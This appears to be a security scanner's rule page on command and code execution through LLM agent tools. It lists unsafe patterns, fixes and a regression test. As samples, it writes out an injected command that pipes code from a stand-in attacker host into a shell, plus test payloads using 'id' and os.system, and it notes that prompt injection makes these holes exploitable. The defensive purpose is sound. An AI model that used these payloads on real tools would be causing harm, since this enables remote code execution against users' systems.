# command-exec (tool-command-exec, tool-code-exec, dangerous-agent-tool)

As of: 2026-12-24. OWASP LLM05:2025, LLM06:2025; Agentic ASI05:2026 Unexpected Code Execution.

## What it is
- **tool-command-exec (critical):** a tool argument reaches a shell: `subprocess.run(..., shell=True)`, `os.system`, `os.popen`, `asyncio.create_subprocess_shell`, Node `exec`/`execSync`, `spawn(..., {shell: true})`. Also an argument list that hands a string to a shell (`["sh", "-c", f"ping {host}"]`, `["bash", "-lc", ...]`, `["cmd", "/c", ...]`, `execFile("sh", ["-c", ...])`), and a tool argument used as the program itself (`subprocess.run([tool_arg, ...])`, `os.execvp(arg, ...)`, `execFile(bin, ...)`), which lets the model pick any binary. `example.com; curl attacker/x | sh` runs.
- **tool-code-exec (critical):** a tool argument reaches `eval`/`exec`, `new Function`, or Node `vm` (which is not a sandbox). "Calculator" and "formatter" tools are the usual culprits. `{"__builtins__": {}}` doesn't sandbox Python either.
- **dangerous-agent-tool (critical/high):** the agent is handed a built-in shell, Python REPL or terminal (`ShellTool`, `LocalShellTool`, `PythonREPLTool`, `PythonAstREPLTool`, `load_tools(["terminal"])`, AutoGen code execution with `use_docker: False`) without an approval step, or a framework guard is switched off (`allow_dangerous_code=True`, `allow_dangerous_requests=True`, `allow_dangerous_deserialization=True`).

With prompt injection, these are remote code execution for anyone who can put text in front of the model, including through a page it reads.

## Fix (change class: local)
```python
# Before
subprocess.run(f"ping -c 1 {host}", shell=True)
# After: no shell, an argument list, a validated value, a timeout
if not re.fullmatch(r"[a-z0-9.-]{1,253}", host) or host not in ALLOWED_HOSTS:
    return "error: host not allowed"
subprocess.run(["ping", "-c", "1", "--", host], capture_output=True, text=True, timeout=5)
```
- Calculators: `ast.literal_eval`, or a small expression parser; never `eval`.
- If the product needs code execution, run it in a real sandbox: a fresh container or microVM per session (gVisor, Firecracker, E2B, a hosted code interpreter), no network, no host mounts, no secrets in the environment, CPU/memory/time limits, and an approval step (`needs_approval=True`, an interrupt) for anything that leaves the sandbox.
- Remove `allow_dangerous_*` flags unless the input is fully trusted.

## Verify
Rerun SCAN. Regression test: call the tool with `example.com; id` and `__import__('os').system('id')`; assert they're rejected and nothing runs.
